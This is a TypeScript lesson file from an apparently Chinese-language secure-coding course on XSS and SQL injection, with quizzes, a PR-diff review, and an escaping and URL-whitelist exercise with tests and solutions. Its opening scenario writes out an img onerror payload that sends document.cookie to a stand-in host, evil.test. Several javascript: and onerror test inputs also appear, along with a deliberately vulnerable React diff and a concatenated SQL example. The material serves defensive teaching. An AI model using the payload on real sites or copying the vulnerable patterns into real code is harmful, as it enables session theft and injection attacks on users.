import type { LessonBody } from '../../schema.js';

const lesson: LessonBody = {
  id: 'xss-injection',
  scenario:
    '你的博客评论区刚上线，有个黑客在昵称里填了 `<img src=x onerror="fetch(\'https://evil.test?c=\'+document.cookie)">`。每个点开文章的人浏览器都会自动执行这行脚本，把登录凭证全偷走了！',
  objectives: [
    {
      text: '用大白话分清“数据”和“指令”，看懂 XSS 跨站脚本和 SQL 注入都是因为“把用户输入直接拼进可执行代码”',
      evidence: '通过 PR Diff 抓出直接拼接 HTML 字符串和危险 URL 的漏洞',
    },
    {
      text: '掌握前端安全渲染、URL 协议白名单（拦截 `javascript:`）以及后端 SQL 参数化占位符防线',
      evidence: '写出 HTML 转义与协议白名单校验函数并通过攻击载荷测试',
    },
  ],
  activities: [
    {
      id: 'predict',
      kind: 'predict',
      title: '先猜一猜',
      prompt:
        '某个同学把评论里的 `<script>` 字符专门替换成空字符串过滤掉了，以为万无一失。如果攻击者改成提交 `<a href="javascript:alert(1)">点我领红包</a>`，点链接时会发生什么？',
      options: [
        {
          id: 'js-url-exec',
          label: '照样执行 JS！因为 `javascript:` 伪协议在点击 `<a>` 标签时会被浏览器当作脚本运行',
          feedback:
            '猜得太准了！靠黑名单删一两个 `<script>` 标签防不住千奇百怪的 HTML 事件属性和 `javascript:` 链接。',
        },
        {
          id: 'safe-without-script',
          label: '只要没有 `<script>` 标签，浏览器绝不可能跑任何 JS 代码',
          feedback:
            '除了 `<script>`，还有 `onerror=`、`onload=`、`href="javascript:..."` 等几十种触发方式。',
        },
      ],
      answer: 'js-url-exec',
    },
    {
      id: 'model',
      kind: 'explain',
      title: '一张空白支票比喻：千万别让用户写的文字变成系统要执行的命令',
      blocks: [
        {
          type: 'text',
          text: '安全漏洞里最经典的 XSS 和 SQL 注入，本质上只有同一句话：**把“客户填的普通资料”，直接当成了“代码/指令”拼接执行**。就像你在汇款单空白处填“100元；并把余额全转给张三”。',
        },
        {
          type: 'flow',
          caption: '守住“数据 ≠ 代码”的两道前后端闸门',
          nodes: [
            '1. 前端渲染：默认文本转义，严禁 raw dangerouslySetInnerHTML',
            '2. 链接校验：只允许 https: / http:，拉黑 javascript:',
            '3. 后端查库：永远用 $1 / ? 参数占位符，拒绝字符串拼接',
          ],
        },
        {
          type: 'compare',
          left: {
            title: '危险做法（数据当代码）',
            items: [
              'el.innerHTML = userComment',
              '允许任何 <a href={userWebsite}>',
              'sql = "SELECT * FROM u WHERE name=\'" + q + "\'"',
            ],
          },
          right: {
            title: '安全做法（严格隔离）',
            items: [
              'el.textContent = userComment（或 React `{comment}`）',
              '用 new URL(u).protocol 检查只放行 http:/https:',
              'db.query("SELECT * FROM u WHERE name = $1", [q])',
            ],
          },
        },
        {
          type: 'callout',
          tone: 'boundary',
          text: '如果真的必须渲染富文本（比如 Markdown 转 HTML），一定要先过成熟的白名单清洗库（如 DOMPurify），千万别自己写正则去替换！',
        },
      ],
    },
    {
      id: 'diff',
      kind: 'diff',
      title: 'PR Diff 审查：30 秒找出隐藏的 XSS 炸弹',
      prompt:
        '一位新手提交了个人主页的“个人简介”和“个人网站链接”展示组件，请点击存在严重安全漏洞的那一段变更（Hunk）：',
      prTitle: 'feat(profile): render user bio and homepage link',
      hunks: [
        {
          id: 'hunk-safe-text',
          file: 'web/ProfileCard.tsx',
          header: '@@ -12,4 +12,4 @@',
          lines: [
            { op: 'ctx', text: 'export function Bio({ bio }: { bio: string }) {' },
            { op: 'add', text: '  return <p className="bio-text">{bio}</p>;' },
            { op: 'ctx', text: '}' },
          ],
          feedback:
            'React 的 `{bio}` 默认会自动做 HTML 字符转义，把 `<script>` 当成纯文字显示，这一段是安全的。',
        },
        {
          id: 'hunk-bad-html-url',
          file: 'web/ProfileLink.tsx',
          header: '@@ -20,4 +20,6 @@',
          lines: [
            { op: 'ctx', text: 'export function ProfileLink({ name, url }: Props) {' },
            { op: 'add', text: '  return (' },
            { op: 'add', text: '    <a href={url} dangerouslySetInnerHTML={{ __html: name }} />' },
            { op: 'add', text: '  );' },
            { op: 'ctx', text: '}' },
          ],
          feedback:
            '火眼金睛！这里一箭双雕踩了两个坑：1）未校验 `url` 放行了 `javascript:...` 恶意链接；2）`dangerouslySetInnerHTML` 直接把未清洗的 `name` 当 HTML 执行！',
        },
      ],
      buggyHunk: 'hunk-bad-html-url',
    },
    {
      id: 'code',
      kind: 'code',
      runtime: 'js',
      title: '动手加固：写出安全的文本转义与外链协议校验器',
      prompt:
        '实现两个安全小助手：1）`escapeHtml(text)` 把 `& < > " \'` 五个特殊字符转义成 HTML 实体（`&amp; &lt; &gt; &quot; &#39;`）；2）`safeExternalUrl(raw)` 解析 URL，仅当协议为 `http:` 或 `https:` 时返回 `url.href`，遇到 `javascript:`、`data:` 或非法 URL 统一返回 `null`。',
      starter:
        'function escapeHtml(text) {\n  // 转义 & < > " \'\n  return String(text);\n}\n\nfunction safeExternalUrl(raw) {\n  // 仅允许 http: 与 https:\n  return null;\n}',
      tests:
        "__run('escapeHtml 能把攻击脚本变成无害纯文本', () => {\n  assert.equal(escapeHtml('<img src=x onerror=\"alert(1)\">'), '&lt;img src=x onerror=&quot;alert(1)&quot;&gt;');\n  assert.equal(escapeHtml(\"a & 'b'\"), 'a &amp; &#39;b&#39;');\n});\n__run('safeExternalUrl 拦截 javascript: 和 data: 只放行 http/https', () => {\n  assert.equal(safeExternalUrl('https://example.com/docs'), 'https://example.com/docs');\n  assert.equal(safeExternalUrl('javascript:alert(1)'), null);\n  assert.equal(safeExternalUrl('  DATA:text/html,<script>'), null);\n  assert.equal(safeExternalUrl('not-a-url'), null);\n});",
      hints: [
        '`escapeHtml` 可以用映射表替换 `/[&<>"\']/g`（注意 `&` 必须对应 `&amp;` 避免二次转义问题）。',
        '`safeExternalUrl` 里用 `try { const u = new URL(String(raw).trim()); ... } catch { return null; }`。',
        '检查 `u.protocol === "http:" || u.protocol === "https:"`，符合就返回 `u.href`，否则返回 `null`。',
      ],
      solution:
        'function escapeHtml(text) {\n  const map = { "&": "&amp;", "<": "&lt;", ">": "&gt;", \'"\': "&quot;", "\'": "&#39;" };\n  return String(text).replace(/[&<>"\']/g, (ch) => map[ch]);\n}\n\nfunction safeExternalUrl(raw) {\n  try {\n    const u = new URL(String(raw).trim());\n    if (u.protocol === "http:" || u.protocol === "https:") {\n      return u.href;\n    }\n    return null;\n  } catch {\n    return null;\n  }\n}',
      python: {
        starter:
          'from urllib.parse import urlparse\n\ndef escape_html(text):\n    # 转义 & < > " \'\n    return str(text)\n\ndef safe_external_url(raw):\n    # 仅允许 http 和 https 且需带域名 netloc\n    return None',
        tests:
          "__run('escape_html 能把攻击脚本变成无害纯文本', lambda: (\n    assert_eq(escape_html('<img src=x onerror=\"alert(1)\">'), '&lt;img src=x onerror=&quot;alert(1)&quot;&gt;'),\n    assert_eq(escape_html(\"a & 'b'\"), 'a &amp; &#39;b&#39;'),\n))\n__run('safe_external_url 拦截 javascript: 和 data: 只放行 http/https', lambda: (\n    assert_eq(safe_external_url('https://example.com/docs'), 'https://example.com/docs'),\n    assert_eq(safe_external_url('javascript:alert(1)'), None),\n    assert_eq(safe_external_url('  DATA:text/html,<script>'), None),\n    assert_eq(safe_external_url('not-a-url'), None),\n))",
        solution:
          'from urllib.parse import urlparse\n\ndef escape_html(text):\n    table = {"&": "&amp;", "<": "&lt;", ">": "&gt;", \'"\': "&quot;", "\'": "&#39;"}\n    return "".join(table.get(ch, ch) for ch in str(text))\n\ndef safe_external_url(raw):\n    cleaned = str(raw).strip()\n    try:\n        parsed = urlparse(cleaned)\n    except ValueError:\n        return None\n    if parsed.scheme in ("http", "https") and parsed.netloc:\n        return cleaned\n    return None',
      },
    },
    {
      id: 'recall',
      kind: 'recall',
      title: '无提示回忆',
      prompt:
        '合上笔记说出：1）XSS 和 SQL 注入为什么本质是同一种错误？2）为什么写个人主页外链时，只防 `<script>` 不够，还必须检查 URL 协议？',
      checklist: [
        '本质都是没有隔离“用户数据”和“系统指令”，把输入直接拼接进了 HTML 或 SQL 字符串执行',
        '黑名单正则容易被大小写、`onerror`、`javascript:` 伪协议绕过；必须使用转义、白名单协议校验和参数化 SQL 占位符',
      ],
    },
    {
      id: 'transfer',
      kind: 'transfer',
      title: '换个场景考考你',
      scenario: '你要写一个按用户名搜索用户的后端接口，收到前端传来的 `keyword`。',
      prompt: '下面哪种查数据库写法才能从根源杜绝 SQL 注入？',
      options: [
        {
          id: 'param-sql',
          label:
            '使用参数化查询：`SELECT id, name FROM users WHERE name = $1` 并把 `[keyword]` 作为独立参数传给驱动',
          feedback:
            '完全正确！参数化查询让数据库在编译 SQL 语法树时就把 `$1` 死死锁定成“纯值”，输入里写 `OR 1=1` 也只是普通文字。',
        },
        {
          id: 'replace-or',
          label: '用字符串过滤把 `keyword` 里的单引号和 `OR` 替换掉，然后继续拼接 SQL',
          feedback:
            '黑名单替换很容易被编码、注释符或双写绕过，甚至误伤姓氏叫 O’Connor 或含 "order" 的正常用户名！',
        },
      ],
      answer: 'param-sql',
    },
  ],
  review: {
    prompt: '检查自己当前项目里渲染用户输入和拼接查询的防线。',
    checklist: [
      '拒绝 innerHTML / dangerouslySetInnerHTML 裸写',
      '所有外部跳转链接走 http/https 协议白名单',
      '数据库查询一律参数化占位符',
    ],
    questions: [
      {
        id: 'q1',
        prompt:
          '配合上一阶段的认证知识，如果不小心出了 XSS 漏洞，哪一招能多保住一命，防止攻击者用 JS 读走登录 Cookie？',
        options: [
          {
            id: 'httponly',
            label:
              '把 Session/Token Cookie 设为 `HttpOnly`，禁止网页里的 `document.cookie` JS 读取它',
            feedback: '知识连成网啦！`HttpOnly` Cookie 专门用来减轻 XSS 偷走登录凭证的危害。',
          },
          {
            id: 'localstorage',
            label: '把令牌存进 `localStorage` 里会更安全',
            feedback:
              '错啦！同一域名下的任何 XSS 脚本都可以直接调用 `localStorage.getItem()` 偷走令牌。',
          },
        ],
        answer: 'httponly',
      },
    ],
  },
  evidence: {
    task: '列出 1 条你自己项目里需要接收用户外链或富文本的字段，写清你打算用哪 2 层安全校验挡住注入。',
    checklist: ['明确了前端展示层与后端存储/查询层的各自防线', '没有依赖脆弱的黑名单关键字替换'],
  },
  sources: ['owasp-xss', 'owasp-top10'],
  updatedAt: '2026-11-25',
};

export default lesson;
